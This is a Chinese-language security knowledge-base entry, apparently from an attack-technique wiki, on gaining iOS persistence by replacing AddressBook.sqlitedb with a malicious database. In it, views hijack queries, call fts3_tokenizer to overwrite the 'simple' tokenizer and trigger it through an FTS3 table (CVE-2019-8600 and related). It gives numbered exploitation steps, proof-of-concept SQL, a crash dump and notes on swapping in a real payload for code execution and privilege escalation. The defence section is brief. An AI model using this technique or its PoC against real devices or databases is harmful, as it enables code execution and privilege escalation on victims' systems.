---
id: mobile-ios-addressbook-sqlitedb-replace-persistence-fts3-tokenizer
title: iOS 持久化：用恶意 AddressBook.sqlitedb 覆盖通讯录库，VIEW 劫持 + fts3_tokenizer 覆盖 simple tokenizer + FTS3 实例化触发，重启后查询即代码执行（CVE-2019-8600/8598/8602/8577）
type: scenario
domain: mobile
path: mobile/ios
technique: ios-addressbook-sqlitedb-replace-fts3-tokenizer-persistence
tags:
- ios
- persistence
- sqlite
- fts3
- tokenizer
- addressbook
- cve-2019-8600
- cve-2019-8577
- privilege-escalation
cve:
- CVE-2019-8600
- CVE-2019-8598
- CVE-2019-8602
- CVE-2019-8577
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T04:03:06+08:00'
  notes: 已对照 content.md 与截图核对：AddressBook.sqlitedb 表定义(图38)、.pwn 的 override/crash 与 ABMultiValueLabel/ABMultiValueEntryKey 同名 VIEW(图39)、崩溃转储 EXC_BAD_ACCESS KERN_INVALID_ADDRESS at 0x4141414141414149/iPhone OS 12.1.1(16C5050a)/iPhone10,4/Contacts[3453](图40)、xCreate 在 +8 的推断与原文一致；修正一处括号说明：原文崩溃转储路径是 Contacts.app 可执行文件路径而非 DB 路径；未本机复现。
url: /docs/mobile/ios/mobile-ios-addressbook-sqlitedb-replace-persistence-fts3-tokenizer/
draft: false
kb_aliases:
- iOS SQLite 持久化
- AddressBook.sqlitedb 替换
- iOS 数据库持久化
- 恶意数据库替换持久化
- contacts DB pwn
- CVE-2019-8600
- CVE-2019-8598
- CVE-2019-8602
- CVE-2019-8577
---

## 一句话结论

iOS 上可执行文件必须带苹果安全启动签名，但 **SQLite 数据库不签名**：把常用数据库 `AddressBook.sqlitedb` 换成恶意版本——用 VIEW 把被查询的表都改成“劫持视图”，一查就执行 `fts3_tokenizer('simple', x'4141414141414141')` 覆盖 simple tokenizer，再 `CREATE VIRTUAL TABLE crash USING FTS3(col, tokenizer='simple')` 实例化触发——设备重启后任意进程查询该库即在查询进程上下文执行代码（原文崩溃转储证实控制流到了伪造 tokenizer 的 xCreate，0x4141414141414149）。

## 原理

- **为什么可用**：iOS 的可执行文件须作为安全启动链的一部分签名；SQLite 数据库文件没有签名机制。攻击者能改数据库文件即可放“数据里的代码”。
- **AddressBook.sqlitedb 被多进程共享查询**：Contacts、FaceTime、SpringBoard、WhatsApp、Telegram、XPCProxy 等都查它，其中部分进程特权更高（可提权）；通知栏/联系人等进程会周期查询。
- **恶意数据库构造**（原文 `AddressBook.sqlitedb.pwn`）：
  - `override` VIEW：`CREATE VIEW override AS SELECT fts3_tokenizer('simple', x'4141414141414141');`（覆盖默认 tokenizer 指针为 0x4141414141414141）；
  - `crash` VIEW：`CREATE VIRTUAL TABLE crash USING FTS3(col, tokenizer='simple');`（实例化被覆盖的 tokenizer 触发调用其函数指针）；
  - 把原库每个表改写成同名 VIEW，把查询重定向到 `(SELECT * FROM override) + (SELECT * FROM crash)`：如 `CREATE VIEW ABMultiValueLabel (value) AS SELECT ((SELECT * FROM override)+(SELECT * FROM crash))`、`CREATE VIEW ABMultiValueEntryKey (value) AS SELECT ((SELECT * FROM override)+(SELECT * FROM crash))`。
- 原有查询（如对 `ABMultiValueLabel` 的查询）会因 VIEW 求值先执行 override 再执行 crash → 触发伪造 tokenizer。
- **崩溃验证**：重启后 Contacts 进程崩溃，`EXC_BAD_ACCESS (SIGSEGV) KERN_INVALID_ADDRESS at 0x4141414141414149`——0x4141414141414141 的假 tokenizer 结构体里，xCreate 指针位于 +8（iVersion 4 字节 + 对齐）即 0x4141414141414149，证明控制权到了 xCreate 函数指针。
- 实际利用时把 xCreate 指向 `system` 等（同 QoP 完整链），即可在查询进程内执行命令/代码。

## 触发条件

- 攻击者能写/替换 iOS 的 `AddressBook.sqlitedb`（如文件系统访问/越狱/其他写文件漏洞）。
- 设备重启后（或进程重新查询该库）有进程（Contacts、FaceTime、SpringBoard 等）执行对该库的查询。
- 该 SQLite 版本可调 `fts3_tokenizer` 指针接口并可用 FTS3 虚拟表（原文 iOS 12.1.1，内核 16C5050a，iPhone10,4 = iPhone 8）。
- 攻击者已知该 iOS 上 libsqlite 的偏移（需按系统版本适配；原文用自己的 QoP 原语完成泄漏→覆盖→触发）。

## 利用步骤

1. 取得目标 iOS 的 `AddressBook.sqlitedb`，用 SQLite 工具读 schema，列出其所有表及查询会用到的列。
2. 构造 `AddressBook.sqlitedb.pwn`：
   - 新增 `override`（覆盖 simple tokenizer 为假对象地址）与 `crash`（FTS3 实例化触发）两个 VIEW；
   - 把原表逐个改写为同名 VIEW，列名保持与原来一致，表达式里引用 `(SELECT * FROM override)+(SELECT * FROM crash)` 等以劫持查询。
3. 将替换文件写回 /private/var/mobile/Library/AddressBook/AddressBook.sqlitedb（iOS 通讯录库的常见位置；原文崩溃转储给出的是 Contacts.app 可执行文件路径 /private/var/containers/Bundle/Application/.../Contacts.app/Contacts，并非 DB 路径）。
4. 重启设备，等待 Contacts/FaceTime/SpringBoard 等进程查询数据库。
5. 观察崩溃（原文 0x4141414141414149）确认控制流；换成真实 payload 即代码执行，并可借更高权限进程提权。
6. 原文报告给苹果得到 CVE-2019-8600、CVE-2019-8598、CVE-2019-8602、CVE-2019-8577。

## PoC

```sql
-- AddressBook.sqlitedb.pwn 的关键对象（原文图 38）
CREATE VIEW override AS SELECT fts3_tokenizer('simple', x'4141414141414141');
CREATE VIRTUAL TABLE crash USING FTS3(col, tokenizer='simple');
-- 原表的同名 VIEW（列名与原表一致）
CREATE VIEW ABMultiValueLabel (value) AS SELECT ((SELECT * FROM override)+(SELECT * FROM crash));
CREATE VIEW ABMultiValueEntryKey (value) AS SELECT ((SELECT * FROM override)+(SELECT * FROM crash));
```

```text
# iOS 崩溃转储（原文）
Process:  Contacts [3453]
Path: /private/var/containers/Bundle/Application/.../Contacts.app/Contacts
OS Version: iPhone OS 12.1.1 (16C5050a)
Exception Type: EXC_BAD_ACCESS (SIGSEGV)
Exception Subtype: KERN_INVALID_ADDRESS at 0x4141414141414149
```

```c
struct sqlite3_tokenizer_module { int iVersion; int (*xCreate)(...); ... };
/* 0x4141414141414141 为 iVersion 起始；xCreate 在 +8 → 0x4141414141414149 崩溃 */
```

原文在 iOS 12.1.1 (iPhone10,4) 重启后取得崩溃转储；未在本机复现。

## 变体与关联

- 同源的 SQLite QoP 机制：[[web-generic-sqli-sqlite-qop-query-oriented-programming-primitives]]、[[web-generic-sqli-sqlite-cve-2015-7036-fts3-tokenizer-pointer-leak-overwrite]]、[[web-generic-sqli-sqlite-malicious-db-ddl-patch-view-query-hijack]]、[[web-generic-sqli-sqlite-qop-full-chain-php-password-stealer-c2]]。
- 变体：替换其它被多进程查询、可写的 SQLite 库；或只读触发。
- 相关 iOS 漏洞卡：[[mobile-ios-voucher-swap-mach-voucher-refcount-uaf-tfp0]] 等。

## 检测与防御

- iOS 系统层面已修复相关 CVE（升级 iOS）；对数据库做完整性/签名校验、沙箱权限限制（App 不能随意写他人数据库）。
- 越狱检测、文件系统完整性监控（监控 AddressBook.sqlitedb 变更）。
- 应用侧校验 schema（拒绝 VIEW 等异常对象）。
